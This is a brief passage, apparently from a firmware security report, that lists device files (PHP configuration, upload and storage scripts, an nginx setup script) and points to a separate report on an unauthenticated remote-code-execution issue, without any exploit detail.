- 固件内文件：`/link/webflex/link/ctx/conf.php`（343-360）、`/link/script/shell/mk_nginx_dev.sh`、`/link/webflex/link/upd/uploadStorage.php`、`/link/webflex/link/ctx/root.php`（`createStorageFolder`）
- 同机其它 relay 未认证条目：`/Users/xuan/SEC/chat/linkpi_encshv2_20260930/REPORT-VULN-relay-rtmpconf-execpull-rce.md`
